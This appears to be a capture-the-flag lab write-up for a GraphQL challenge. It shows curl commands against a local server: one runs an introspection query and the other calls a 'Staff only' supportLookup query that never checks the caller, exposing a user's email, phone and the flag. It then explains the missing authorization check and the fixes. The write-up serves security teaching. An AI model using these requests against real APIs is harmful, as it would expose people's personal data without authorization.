# GQL1: Introspection reveals an unprotected staff query

**Hint:** GraphQL APIs can describe themselves. Ask `/graphql` what queries it has, not just the ones the app uses.

## Exploit

Ask for the schema with an introspection query:

```bash
curl -s http://127.0.0.1:8000/graphql -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \
  -d '{"query": "{ __schema { queryType { fields { name description } } } }"}'
```

Besides `me`, `user` and `account` there's `supportLookup`, described as "Staff only". Call it anyway:

```bash
curl -s http://127.0.0.1:8000/graphql -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \
  -d '{"query": "{ supportLookup(username: \"ben\") { email phone supportNote ticketKey } }"}'
```

`ticketKey` is the flag. You also get Ben's email, phone and an internal support note.

## Why it works

Two problems stack up:

1. **Introspection is on.** Every GraphQL server can answer `__schema` queries by default. That's handy
   for developer tools, but it hands an attacker a complete map: every query, mutation, field and argument,
   including ones the app never calls.
2. **The staff query never checks the caller.** `supportLookup` was written for an internal tool, and the
   developers assumed nobody outside would know it existed. Its description says "Staff only"; its
   resolver doesn't.

The second one is the real bug. Hiding something isn't the same as protecting it.

## Fix

`graphql_api.py`, `support_lookup()`: the secure build refuses unless the caller's role is `support` or
`admin`. That check is the fix.

As defence in depth, the secure build also:

- adds graphql-core's `NoSchemaIntrospectionCustomRule`, so `__schema` and `__type` queries are rejected;
- strips "Did you mean 'supportLookup'?" from error messages. Without that, an attacker can rebuild most of
  the schema by guessing field names and reading the suggestions, even with introspection off (tools like
  Clairvoyance automate exactly this).
